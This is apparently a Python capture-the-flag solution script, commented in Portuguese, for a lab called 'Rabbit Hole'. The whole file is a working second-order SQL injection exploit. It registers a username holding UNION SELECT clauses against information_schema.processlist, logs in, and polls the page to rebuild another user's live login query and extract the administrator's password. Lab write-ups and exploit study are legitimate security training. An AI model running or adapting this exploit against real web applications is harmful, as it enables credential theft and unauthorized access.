#!/usr/bin/env python3
"""Recupera a consulta de login do laboratório Rabbit Hole por SQLi armazenada."""

import argparse
import re
import time
from html.parser import HTMLParser

import requests


class TableCells(HTMLParser):
    def __init__(self):
        super().__init__()
        self.in_cell = False
        self.values = []

    def handle_starttag(self, tag, attrs):
        if tag == "td":
            self.in_cell = True

    def handle_endtag(self, tag):
        if tag == "td":
            self.in_cell = False

    def handle_data(self, data):
        if self.in_cell and data.strip():
            self.values.append(data.strip())


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("ip", help="IP da Lab Machine")
    parser.add_argument("--seconds", type=int, default=300)
    args = parser.parse_args()
    base = f"http://{args.ip}"

    # Cada célula do painel exibe apenas 16 caracteres. As oito cláusulas
    # recompõem até 128 caracteres do texto da consulta em andamento.
    clauses = [
        "UNION ALL SELECT 1,SUBSTR(info,{offset},16) "
        "FROM information_schema.processlist "
        "WHERE info LIKE '%password%' AND info NOT LIKE '%processlist%'".format(offset=offset)
        for offset in range(1, 129, 16)
    ]
    injected_username = '" ' + " ".join(clauses) + " -- -"
    session = requests.Session()
    form = {"username": injected_username, "password": "rabbit-local-test"}
    session.post(base + "/register.php", data={**form, "submit": "Submit Query"}, timeout=15).raise_for_status()
    login = session.post(base + "/login.php", data={**form, "login": "Submit Query"},
                         allow_redirects=False, timeout=15)
    if login.status_code != 302:
        raise SystemExit(f"Login de teste não criou sessão: HTTP {login.status_code}")

    end = time.monotonic() + args.seconds
    while time.monotonic() < end:
        response = session.get(base + "/", timeout=15)
        response.raise_for_status()
        cells = TableCells()
        cells.feed(response.text)
        for index, value in enumerate(cells.values):
            if value.startswith("SELECT * from us"):
                query = "".join(cells.values[index:])
                match = re.search(r"password=md5\('([^']+)'\)", query)
                if match:
                    print("Consulta do administrador capturada.")
                    print("Senha de admin:", match.group(1))
                    return
        time.sleep(0.2)
    raise SystemExit("Consulta não apareceu; execute novamente enquanto a rotina de login estiver ativa.")


if __name__ == "__main__":
    main()
